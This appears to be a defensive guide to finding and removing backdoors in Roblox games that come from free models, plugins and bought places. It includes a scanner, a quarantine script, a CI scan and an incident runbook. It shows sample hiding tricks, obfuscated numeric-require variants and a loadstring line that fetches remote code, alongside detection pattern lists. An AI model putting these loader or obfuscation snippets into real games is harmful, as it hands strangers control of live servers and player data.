---
created: 2026-11-28
updated: 2026-12-01
verified: 2026-11-28
tags: [roblox, luau, security, backdoors, plugins, toolbox]
source: claude-chat
cssclasses: [sec-roblox]
type: guide
summary: "How backdoors get into Roblox games through free models, plugins and required asset IDs, the tricks they use to hide (getfenv, string building, obfuscation, numeric require, HTTP loaders), a command-bar scanner to find them, how to clean a place, plugin permissions to keep tight, and what to do if a backdoor ran in a live game."
use-when: ["inserting a free model or Creator Store asset into a game", "installing a Studio plugin", "a game suddenly shows strange GUIs, admin commands or messages you didn't add", "auditing a place you inherited or bought", "reviewing AI-inserted assets"]
stack: [roblox, luau]
level: beginner
---

# Free Models, Plugins and Backdoors - Staying Safe

> [!summary] TL;DR
> - A **backdoor** is hidden code that lets someone else run commands in your live servers: usually a `require(<asset id>)` that pulls a remote module, a remote that runs whatever string it's sent, or an HTTP call that downloads code.
> - They arrive in **free models** (scripts buried inside a tree or car), **plugins** (which can write scripts into every place you open), and **inherited or bought places**.
> - Red flags in source: `require(` with a number or computed value, `getfenv`/`setfenv`, `loadstring`, long `string.char`/`\x` escapes, `string.reverse`, huge one-line scripts, scripts named "Weld", "Fix", "Anti-Virus", "Vaccine" or blank names.
> - Before publishing: run the **scanner** below, check every `Script`/`ModuleScript` you didn't write, keep `ServerScriptService.LoadStringEnabled` **off**, and keep *Allow HTTP Requests* off unless you need it.
> - Plugins: install only from creators you can verify, review **Script Injection** and HTTP domain prompts carefully, and remove plugins you don't use.
> - If a backdoor ran live: remove it, publish, restart all servers, check DataStores and Open Cloud keys, and audit admin/ban logs.

## Use this note when
- You're about to insert a Toolbox/Creator Store model, or an AI agent inserted one for you.
- Something in your game is behaving like an admin panel you never made.
- You're installing a plugin that asks for permissions.
- Read instead: [[Common Roblox Exploits and How to Stop Them]] for client exploiters (different threat: they can't run server code without a backdoor); [[Client-Server Architecture and Remote Security]] for remote design; [[Dependency and Supply-Chain Hygiene]] for packages in general.

## Threat model in one table

| Source | What it can do | How it gets in |
|---|---|---|
| Free model with a server `Script` | Run any server code in your live game | You insert it; scripts run when the game starts |
| Free model with a `require(id)` | Fetch and run a module the attacker can **update later** | Same; the payload changes after you checked |
| Plugin | Read and change any open place, write scripts, make HTTP calls (with permission) | You install it; it runs every time Studio opens |
| Bought / inherited place | Everything above, already inside | Transfer of a place or group |
| Collaborator account compromise | Same as a malicious editor | Phished account with Edit access ([[Team Create, Collaboration and Hiring Roblox Devs]]) |
| Package you don't control | Updated package content flows into your place | Auto-update packages from someone else |

A client exploiter **cannot** run server code on their own. A backdoor is what turns "an exploiter" into "someone with full server control" — it's the worst thing that can be in your place.

## How backdoors hide

### 1. Numeric `require`
`require(1234567890)` loads a **MainModule** published by another account. Roblox removed third-party **closed-source** modules years ago, but a **public** module (or one owned by the game owner/group) can still be required by ID in live servers. The attacker publishes a harmless module, you check it, then they update it.

Variants that dodge a naive search:
```lua
-- (examples of what to look for, not code to use)
require(tonumber("12" .. "34567890"))
local r = getfenv()["req" .. "uire"]; r(0x4996D2D2)
local f = require; f(math.floor(1.23456789e9))
_G["\114\101\113\117\105\114\101"](id)   -- "require" in decimal escapes
```

### 2. `getfenv` / `setfenv`
Used to fetch globals by computed names (`getfenv()["loadstring"]`) so the word never appears. Using them also disables some Luau optimisations — legitimate modern code almost never needs them. **Treat any `getfenv`/`setfenv` in a model as malicious until proven otherwise.**

### 3. `loadstring` + HTTP
```lua
-- what a loader looks like
loadstring(game:GetService("HttpService"):GetAsync("https://<paste site>/raw/xyz"))()
```
It only works if `ServerScriptService.LoadStringEnabled` is true **and** HTTP requests are allowed. Keep both off unless you need them, and if you need HTTP, don't also enable `loadstring`.

### 4. Remote-executor backdoors
A hidden server script creates a `RemoteEvent` with a bland name and runs whatever it receives (via `loadstring` or an embedded Luau interpreter module). "Serverside executor" groups scan games for known remote names. Finding a remote you didn't create — especially in `ReplicatedStorage` or under `Workspace` — is a strong signal.

### 5. Obfuscation and placement
- Hundreds of blank lines then code at column 300 so it's off-screen in the editor.
- Script named `Weld`, `Fix`, `ThumbnailCamera`, `Anti-Lag`, `Vaccine`, `Spread`, or named like a Roblox service.
- Placed deep inside a model, or in a `Part` with `Transparency = 1`.
- Code built from `string.char(...)` lists, `string.reverse`, base64 decoders, or bytecode-like tables.
- "Anti-virus" models that claim to clean viruses and install their own.
- `script.Parent = nil` or `script:Destroy()` at the top, so the script disappears from the tree while its code keeps running.

### 6. Delayed or conditional triggers
Payload runs only in **live servers** (`if not RunService:IsStudio()`), only after N minutes, or only if the place is above a certain visit count. Testing in Studio shows nothing.

## Plugins and their permissions

Plugins run with Studio-level power over the places you open. Roblox added prompts for two sensitive powers:
- **Script Injection** (script modification) — asked the first time a plugin tries to create or modify scripts. Your choice is remembered, even across reinstall. Manage it later in **Plugins → Manage Plugins → pencil icon → Script Injection**.
- **HTTP requests** — asked per domain (each subdomain separately). Local plugins (files in your Plugins folder) bypass these prompts.

Rules:
- A building or lighting plugin has **no reason** to need Script Injection. A Rojo, linter or code tool does.
- An HTTP request to a paste site, Discord webhook or unknown domain from a plugin that "aligns parts" is a red flag — deny.
- Prefer plugins with a visible creator history, a DevForum thread, and source on GitHub. Ratings and download counts can be faked.
- Copycat plugins: clones of popular plugins with near-identical names and thumbnails. Install from the creator's own link.
- Remove plugins you don't use. Every installed plugin runs on every Studio open.
- Local plugins bypass permission prompts — only drop `.rbxm` files into the Plugins folder from sources you trust.

The built-in **Studio MCP server** is a similar trust question: any connected MCP client can change your place. See [[Using AI with Roblox Studio - Assistant, Studio MCP and Claude Code with Rojo]].

## Before inserting a free model
1. Prefer assets from creators you know, or Roblox-made assets.
2. Insert it into an **empty test place** first.
3. Expand the whole tree. Count scripts. A tree, house or car usually needs **zero** scripts; a vehicle might need one you can read in a minute.
4. Delete every script you don't need. Read the rest fully.
5. Run the scanner (below).
6. Only then copy the cleaned model into your real place — or better, re-publish it as your **own** asset/package so the version you checked is the one you use.

## Scanner (command bar)

Paste into the Studio command bar (Edit mode). It lists every script outside folders you expect, and flags suspicious source patterns. Command bar code can read `Source`.

Not run — check before use.

```lua
--!strict
-- Studio command bar: backdoor scan. Read-only; prints findings.
local EXPECTED_ROOTS = {
	game:GetService("ServerScriptService"),
	game:GetService("ReplicatedStorage"),
	game:GetService("StarterPlayer"),
	game:GetService("StarterGui"),
}

local PATTERNS: { { name: string, pat: string } } = {
	{ name = "numeric require", pat = "require%s*%(%s*[%d%(]" },
	{ name = "computed require", pat = "require%s*%(%s*tonumber" },
	{ name = "getfenv", pat = "getfenv" },
	{ name = "setfenv", pat = "setfenv" },
	{ name = "loadstring", pat = "loadstring" },
	{ name = "string.char chain", pat = "string%.char%s*%(%s*%d+%s*,%s*%d+%s*,%s*%d+" },
	{ name = "decimal escapes", pat = "\\%d%d%d\\%d%d%d\\%d%d%d" },
	{ name = "hex escapes", pat = "\\x%x%x\\x%x%x\\x%x%x" },
	{ name = "string.reverse", pat = "string%.reverse" },
	{ name = "http get", pat = "GetAsync%s*%(%s*[\"']https?://" },
	{ name = "InsertService", pat = "InsertService" },
	{ name = "MarketplaceService prompt", pat = "PromptPurchase" },
	{ name = "self-hiding", pat = "script%.Parent%s*=%s*nil" },
	{ name = "webhook", pat = "discord%.com/api/webhooks" },
}

local function isUnderExpected(inst: Instance): boolean
	for _, root in EXPECTED_ROOTS do
		if inst:IsDescendantOf(root) then return true end
	end
	return false
end

local function longestLine(src: string): number
	local longest = 0
	for line in string.gmatch(src, "[^\n]*") do
		if #line > longest then longest = #line end
	end
	return longest
end

local found = 0
for _, inst in game:GetDescendants() do
	if inst:IsA("LuaSourceContainer") then
		local ok, src = pcall(function() return (inst :: any).Source :: string end)
		if not ok or typeof(src) ~= "string" then continue end
		local hits = {}
		for _, p in PATTERNS do
			if string.find(src, p.pat) then table.insert(hits, p.name) end
		end
		if longestLine(src) > 400 then table.insert(hits, "very long line") end
		local misplaced = not isUnderExpected(inst)
		if misplaced and inst:IsA("Script") then table.insert(hits, "server script outside expected folders") end
		if #hits > 0 then
			found += 1
			warn(("[Scan] %s (%s): %s"):format(inst:GetFullName(), inst.ClassName, table.concat(hits, ", ")))
		end
	end
end

-- Remotes you may not have created
for _, inst in game:GetDescendants() do
	if inst:IsA("RemoteEvent") or inst:IsA("RemoteFunction") or inst:IsA("UnreliableRemoteEvent") then
		print(("[Scan] remote: %s"):format(inst:GetFullName()))
	end
end

local sss = game:GetService("ServerScriptService") :: any
print(("[Scan] done. %d scripts flagged. LoadStringEnabled=%s HttpEnabled=%s"):format(
	found, tostring(sss.LoadStringEnabled), tostring(game:GetService("HttpService").HttpEnabled)))
```

How to read results:
- **Any** numeric `require`, `getfenv`, `setfenv` or `loadstring` in a script you didn't write → delete the script, or the whole model.
- A server script in `Workspace` from a model → open and read it. Most are junk.
- A remote you don't recognise → find who references its name (`Find All` / `Ctrl+Shift+F` across scripts).
- False positives: your own legitimate `require(ReplicatedStorage.X)` won't match (pattern looks for a digit or parenthesis after `require(`); a localisation table may have escapes; `InsertService` is legitimate in some games.
- The scanner won't catch everything — a clever payload can avoid all patterns. Your real defence is "no scripts from strangers".

## Cleaning a place

1. **Back up**: File → Save to File (a local `.rbxl` copy).
2. Run the scanner. Delete flagged scripts and the models they came from.
3. Search all scripts (`Ctrl+Shift+F`) for `require(`, `getfenv`, `loadstring`, `HttpService`, and any remote names you found.
4. Check **Game Settings → Security**: *Allow HTTP Requests*, *Enable Studio Access to API Services*, *Allow Third Party Sales*, *Allow Third Party Teleports*. Turn off what you don't need.
5. Check `ServerScriptService.LoadStringEnabled` is **false**.
6. Check plugins: remove ones you don't recognise; review Script Injection grants.
7. If you can't find it: open **version history** (Creator Hub → place → Version History) and restore the last version before the problem started, then re-apply your own changes.
8. Publish, then restart all servers (Creator Hub → Server management; see [[Places, Teleports and Server Management]]).

### If a backdoor ran in live servers
Assume it could do anything the server could:
- **DataStores:** it may have edited or wiped data. Check a sample of profiles, the economy totals in analytics, and leaderboard outliers. Restore keys from DataStore versions if needed ([[DataStores, Session Locking and ProfileStore]]).
- **Bans and moderation:** check your audit log for bans or kicks you didn't issue ([[Admin, Moderation and Reporting Tools]]).
- **Secrets:** rotate any API key or webhook URL that was readable by server scripts. Move secrets into the experience **Secrets Store** (`HttpService:GetSecret`), never in source.
- **Purchases:** check for prompts of other people's items (`PromptPurchase` of third-party assets is a monetisation scam pattern).
- **Players:** if it showed messages or GUIs, post a short note in your community.

## Preventing it in the first place
- **No scripts from strangers.** Use models for geometry; write behaviour yourself or use well-known open-source libraries pinned via Wally ([[Frameworks and Libraries]]).
- **Own your packages.** Re-publish checked assets under your account/group. Don't auto-update packages owned by someone else.
- **File-first projects** (Rojo + Git) make injected scripts visible: anything in Studio that isn't in your repo stands out on the next sync or diff. See [[Studio Workflow, Tooling and Testing]].
- **Pre-publish check** in CI: grep the repo for the red-flag patterns and fail the build.
- **Limit editors.** Fewer accounts with Edit access, 2-step verification on all of them.

### Runtime tripwire (optional)

A server script that warns if new scripts or remotes appear at runtime in places they shouldn't. It won't stop a backdoor that's already running first, but it catches injected tools and late loaders.

Not run — check before use.

```lua
--!strict
-- ServerScriptService/Security/Tripwire.server.luau
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local RunService = game:GetService("RunService")

local ALLOWED_REMOTES: { [string]: boolean } = {}
for _, r in (ReplicatedStorage:WaitForChild("Remotes")):GetChildren() do
	ALLOWED_REMOTES[r.Name] = true
end

local function report(kind: string, inst: Instance)
	warn(("[Tripwire] unexpected %s: %s"):format(kind, inst:GetFullName()))
	-- send to your audit log / webhook proxy here (rate-limited)
end

local function watch(root: Instance)
	root.DescendantAdded:Connect(function(inst)
		if inst:IsA("RemoteEvent") or inst:IsA("RemoteFunction") or inst:IsA("UnreliableRemoteEvent") then
			if not (inst.Parent and inst.Parent.Name == "Remotes" and ALLOWED_REMOTES[inst.Name]) then
				report("remote", inst)
			end
		elseif inst:IsA("Script") and not RunService:IsStudio() then
			report("server script", inst)
		end
	end)
end

watch(ReplicatedStorage)
watch(workspace)
```

Tune it: tools in a player's Backpack contain scripts; character models get `Animate`. Exclude those paths or you'll drown in warnings.

## Worked example

You downloaded a "Free Obby Kit" with 40 stages, and your live game started showing a "Join our group for free admin!" banner.

1. Save a local copy. Run the scanner. It flags `Workspace.Stage17.KillBrick.Weld` (`numeric require`, `server script outside expected folders`) and `Workspace.Stage3.Part.Script` (`getfenv`, `very long line`).
2. Open `Weld`: 200 blank lines, then `require(tonumber("4" .. "8812" .. "33901"))`. Delete it. Open the other: one line with `getfenv()[string.reverse("gnirtsdaol")]`. Delete it.
3. Search for remotes: `ReplicatedStorage.RemoteEvent_` (blank-ish name) not in your `Remotes` folder. Find All for its name: referenced only by the deleted scripts. Delete it.
4. Kill bricks in the kit each had their own copy of a kill script. Replace all with one server script that tags kill parts with `CollectionService` and handles `Touched` centrally — fewer scripts, nothing to hide behind.
5. Security settings: *Allow HTTP Requests* was on (the kit's readme told you to). Turn it off. `LoadStringEnabled` was false — good, the loadstring path never worked, but the `require` path did.
6. Publish; restart servers. Check the economy: no profile anomalies. Check audit log: no unauthorised bans.
7. Add the red-flag grep to CI so the next kit can't slip through.

## What great looks like

| Area | Quality bar |
|---|---|
| Inventory | You can list every script in the place and say who wrote it; anything not in your repo or your own code is either deleted or reviewed line by line |
| Third-party content | Only geometry, meshes, textures and audio from strangers; behaviour scripts come from you or pinned open-source libraries |
| Settings | `LoadStringEnabled` false; HTTP off unless a named feature needs it; third-party sales and teleports off unless needed; checked before every publish |
| Plugins | Fewer than ~10 installed; each one has a known creator; Script Injection only for code tools; HTTP domains reviewed |
| CI | A red-flag scan fails the build if `getfenv`, `setfenv`, `loadstring`, numeric `require` or webhook URLs appear in the repo |
| Secrets | Only in the Secrets Store; rotated after any incident or team change |
| Response | A written incident runbook (below) that someone other than the owner can follow |

## Code: quarantine a model before use

Select a freshly inserted model in a **test place** and run this in the command bar. It moves every script (server, local, module) into a `Quarantine` folder in `ServerStorage` (where nothing runs), lists them, and removes remotes and suspicious instances. The model keeps its geometry.

Not run — check before use.

```lua
--!strict
-- Command bar (Edit mode). Strips behaviour from the selected models.
local Selection = game:GetService("Selection")
local ServerStorage = game:GetService("ServerStorage")

local quarantine = ServerStorage:FindFirstChild("Quarantine") or Instance.new("Folder")
quarantine.Name = "Quarantine"
quarantine.Parent = ServerStorage

local REMOVE_CLASSES: { [string]: boolean } = {
	RemoteEvent = true, RemoteFunction = true, UnreliableRemoteEvent = true,
	BindableEvent = true, BindableFunction = true,
}

local moved, removed = 0, 0
for _, root in Selection:Get() do
	local box = Instance.new("Folder")
	box.Name = root.Name .. "_scripts"
	box.Parent = quarantine
	for _, inst in root:GetDescendants() do
		if inst:IsA("LuaSourceContainer") then
			print(("[Quarantine] %s (%s)"):format(inst:GetFullName(), inst.ClassName))
			inst.Parent = box
			moved += 1
		elseif REMOVE_CLASSES[inst.ClassName] then
			print(("[Quarantine] removed %s %s"):format(inst.ClassName, inst:GetFullName()))
			inst:Destroy()
			removed += 1
		end
	end
end
print(("[Quarantine] moved %d script(s), removed %d remote/bindable(s). Read each before restoring any."):format(moved, removed))
```

Restore a script only after reading all of it. Most models (trees, buildings, props) need none; vehicles and doors need one you can rewrite in a few minutes.

## Code: CI red-flag scan for a Rojo repo

Fails the pull request if red-flag patterns appear in Luau source or in XML model files (`.rbxmx`, `.rbxlx`) committed to the repo. Binary `.rbxm`/`.rbxl` can't be grepped — convert them to XML or keep them out of the repo.

Not run — check before use. Python 3.10+, standard library only.

```python
#!/usr/bin/env python3
"""ci/redflags.py — exit 1 if suspicious Luau patterns are found."""
import re, sys, pathlib

PATTERNS = {
    "getfenv/setfenv": re.compile(r"\b[gs]etfenv\b"),
    "loadstring": re.compile(r"\bloadstring\b"),
    "numeric require": re.compile(r"\brequire\s*\(\s*(?:\d|tonumber|math\.|0x)"),
    "webhook url": re.compile(r"discord(?:app)?\.com/api/webhooks", re.I),
    "escaped bytes": re.compile(r"(?:\\\d{2,3}){6,}"),
    "string.reverse": re.compile(r"string\.reverse"),
}
ALLOW_FILE = pathlib.Path("ci/redflags-allow.txt")  # "path:pattern" lines for reviewed exceptions
allowed = set(ALLOW_FILE.read_text().split()) if ALLOW_FILE.exists() else set()

failures = []
for path in pathlib.Path(".").rglob("*"):
    if path.suffix not in {".luau", ".lua", ".rbxmx", ".rbxlx"} or "Packages" in path.parts:
        continue
    text = path.read_text(encoding="utf-8", errors="replace")
    for name, rx in PATTERNS.items():
        for m in rx.finditer(text):
            if f"{path.as_posix()}:{name}" in allowed:
                continue
            line = text.count("\n", 0, m.start()) + 1
            failures.append(f"{path}:{line}: {name}")

for f in failures:
    print(f)
print(f"{len(failures)} red flag(s)")
sys.exit(1 if failures else 0)
```

```yaml
# .github/workflows/redflags.yml
name: redflags
on: [pull_request]
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-python@v7
        with: { python-version: "3.12" }
      - run: python ci/redflags.py
```

Wally `Packages/` is skipped because it's pinned third-party code you review on upgrade; scan it on version bumps by removing the skip for that run.

## Code: secrets the right way

Not run — check before use. Secrets are added in Creator Hub (experience → Secrets) with a domain restriction; Studio needs a local test value.

```lua
--!strict
-- ServerScriptService/Services/Webhooks.luau (server only)
local HttpService = game:GetService("HttpService")

local Webhooks = {}

function Webhooks.post(path: string, body: { [string]: any }): boolean
	local ok, secret = pcall(function()
		return HttpService:GetSecret("audit_endpoint") -- Secret object, not a plain string
	end)
	if not ok then
		warn("audit secret missing")
		return false
	end
	local url = (secret :: Secret):AddPrefix("https://") -- build the URL without exposing the value
	local sent = pcall(function()
		HttpService:RequestAsync({
			Url = url,  -- some APIs accept Secret values directly; check the HttpService docs
			Method = "POST",
			Headers = { ["Content-Type"] = "application/json" },
			Body = HttpService:JSONEncode({ path = path, data = body }),
		})
	end)
	return sent
end

return Webhooks
```

The HttpService reference (checked 2026-12-01) shows `GetSecret` returning a `Secret`, `Secret:AddPrefix(...)` used to build a URL, and a `Secret` passed directly as an `x-api-key` header value in `RequestAsync`; plugins can't read local secrets. Whether a `Secret` works in a request body isn't stated. The rule that matters: the secret value never appears in source, chat or logs.

## Incident runbook (a backdoor ran live)

| Time | Action |
|---|---|
| 0–15 min | Set the game private **or** remove the script and publish; restart all servers (Server management) |
| 15–60 min | Rotate Open Cloud keys, webhook URLs and Secrets Store values; remove unknown editors; check Script Injection grants |
| 1–4 h | Compare DataStore samples and economy totals to the day before; check leaderboards for outliers; check ban/audit logs for actions you didn't take |
| Same day | Restore damaged keys from DataStore versions; revert bans; post a short, factual note to the community |
| Within a week | Root cause (which model/plugin/account), add its pattern to the CI scan, write it up in the project's incident log ([[Security Mistakes, Incidents and Threat Model]]) |

## Second worked example: auditing a bought game

A small studio buys a working tower defense game (place file + group transfer).

1. **Freeze**: keep the game private until the audit is done. Remove all previous owners' roles; change group ownership; enable 2-step verification on the new owner.
2. **Inventory**: export the place to `.rbxlx` (File → Save to File As, XML) and run `ci/redflags.py` on it. Then run the command-bar scanner and list every remote.
3. **Map behaviour**: for each server script, write one line: what it does. Anything without a clear job gets deleted.
4. **Settings and products**: check HTTP, LoadString, third-party sales/teleports; review every developer product and pass price; check the Secrets Store and rotate everything.
5. **Data**: read a sample of DataStore keys with the Open Cloud DataStore API to learn the schema before touching save code ([[Open Cloud and External Tools for Roblox]]).
6. **Move to Rojo** so every future change is a reviewed diff ([[Studio Workflow, Tooling and Testing]]).
7. **Relaunch** with a dated update note.

The same "inventory → remove what you can't explain → pin → scan in CI" pattern applies to browser extensions and npm dependencies; see [[Dependency and Supply-Chain Hygiene]].

## Common AI mistakes
- **Inserting a Toolbox model "to save time"** for logic like admin commands, doors or vehicles. Write the logic; insert only geometry.
- **Suggesting `require(assetId)` for a popular admin system.** Vendor the source into the repo at a pinned version instead.
- **Enabling HTTP or `LoadStringEnabled` to make a snippet work.** Find another way; these widen the attack surface.
- **Writing a client-side "anti-backdoor"**. Backdoors run on the server; clients can't see or stop them.
- **Pasting webhook URLs or keys into scripts** "for testing". Use the Secrets Store even in tests.
- **Trusting a scanner result as proof of safety.** It finds markers, not intent.

## Checklist
- [ ] Every inserted model inspected in a test place; unneeded scripts deleted.
- [ ] Scanner run before every publish of a place with third-party content.
- [ ] No numeric/computed `require`, `getfenv`, `setfenv`, `loadstring` anywhere.
- [ ] `LoadStringEnabled` off; HTTP off unless needed; third-party sales/teleports off unless needed.
- [ ] Plugins reviewed; Script Injection granted only to code tools; unknown HTTP domains denied.
- [ ] Checked assets re-published under your own account/group.
- [ ] Secrets in the Secrets Store, not source.
- [ ] Editors have 2-step verification; minimal Edit access.

## Pitfalls
- **"I read the module, it was fine"** → it was updated afterwards. Never require by ID what you don't own.
- **Testing in Studio only** → payload checks `IsStudio()` and stays quiet. Read the code; don't rely on behaviour.
- **Trusting "anti-virus" models** → many are backdoors. Use the scanner, not a model.
- **Leaving HTTP on "just in case"** → enables loaders and data exfiltration.
- **Granting Script Injection to every plugin** → any of them can write scripts into every place you open.
- **Deleting the obvious script and stopping** → there are often two or three copies. Re-scan after cleaning.
- **AI agent inserting assets** via MCP `insert_asset` → same risk as any free model. Scan after every insert.

## FAQ

**Q: Can Roblox detect backdoors for me?**
Creator Store moderation removes some, but not reliably and not after a module is updated. Treat it as a bonus, not protection.

**Q: Is every `require` with a number a backdoor?**
Not always — some legitimate tools load their own published modules by ID. But you then depend on someone else not changing it. Vendor the code instead.

**Q: Can I turn off `require` by asset ID for my game?**
There's no per-experience setting for this as of 2026-11 (it's a long-standing DevForum request) — **unverified** whether one has shipped since.

**Q: Do LocalScripts in free models matter?**
Less (they run on clients, with client powers), but they can still show fake purchase prompts or phishing GUIs. Delete what you don't need.

**Q: How do I check a plugin's code?**
Some plugins are open on GitHub — build from source. Otherwise, insert the plugin's model (if public) into a test place and read it; obfuscated plugins are a reason to skip.

**Q: Someone offered to "fix my game" if I give them Edit access.**
Don't. Use a contract and give access only through a group role you can remove ([[Team Create, Collaboration and Hiring Roblox Devs]]).

**Q: Do packages protect me?**
Only if you own them. A package from another creator with auto-update brings their changes into your place.

**Q: What about Wally packages?**
They're source on GitHub with versions; pin exact versions and review updates ([[Dependency and Supply-Chain Hygiene]]).

**Q: Are meshes, images and audio from the Creator Store safe?**
Assets without scripts can't run code. Check for moderation issues and licensing; check meshes for hidden child scripts after insert (MeshParts can still have children).

**Q: Can a plugin steal my place?**
A plugin can read everything open in Studio and, with an approved HTTP domain, send it out. Deny HTTP to domains you don't recognise and remove unused plugins.

**Q: The game is in Rojo — do I still need the command-bar scanner?**
Yes for anything built in Studio (maps, models, UI with scripts) that Rojo doesn't manage. Rojo only protects the folders it syncs.

## Unverified / changes fast
- Secrets in request bodies, and any `Secret` methods beyond `AddPrefix` — not stated in the HttpService reference (2026-12-01).
- Whether a per-experience setting to block third-party `require` exists in late 2026: **unverified** (none found).
- A DevForum user report (2025) says the Creator Store blocks uploads containing a require of an external asset ID — **unverified** as official policy.
- Exact location of plugin HTTP domain approvals in current Studio UI: **unverified**; Script Injection is under Manage Plugins.
- Settings names in Game Settings → Security change occasionally.

## Real-world references
- DevForum threads on "Removing Support for Third Party Closed Source Modules" and "Introducing Plugin Script Modification Permissions" describe the platform changes these defences rely on.
- Backdoors spreading through popular-looking free models (trees, cars, admin kits) are a long-running, well-documented pattern on the DevForum.

## Sources
- https://devforum.roblox.com/t/removing-support-for-third-party-closed-source-modules/207932 — closed-source third-party modules removed; public ones still requireable (checked 2026-11-28 via search summary).
- https://devforum.roblox.com/t/introducing-plugin-script-modification-permissions/877312 — Script Injection prompt, remembered choice (checked 2026-11-28 via search summary).
- https://devforum.roblox.com/t/introducing-plugin-http-permissions/493269 — per-domain plugin HTTP permissions, local plugins bypass (checked 2026-11-28 via search summary).
- https://create.roblox.com/docs/studio/plugins — plugins from the Creator Store, local plugins folder (checked 2026-11-28).
- https://create.roblox.com/docs/reference/engine/classes/ServerScriptService — `LoadStringEnabled`.
- https://create.roblox.com/docs/reference/engine/classes/HttpService — `GetSecret` returns `Secret`; `AddPrefix`; Secret as a header value; plugins can't access local secrets (checked 2026-12-01).

## Related
- [[Common Roblox Exploits and How to Stop Them]]
- [[Client-Server Architecture and Remote Security]]
- [[Using AI with Roblox Studio - Assistant, Studio MCP and Claude Code with Rojo]]
- [[Team Create, Collaboration and Hiring Roblox Devs]]
- [[Studio Workflow, Tooling and Testing]]
- [[Dependency and Supply-Chain Hygiene]]
- [[Admin, Moderation and Reporting Tools]]
- [[Frameworks and Libraries]]
- [[Security Mistakes, Incidents and Threat Model]]
- [[Open Cloud and External Tools for Roblox]]
- [[Roblox Development MOC]]
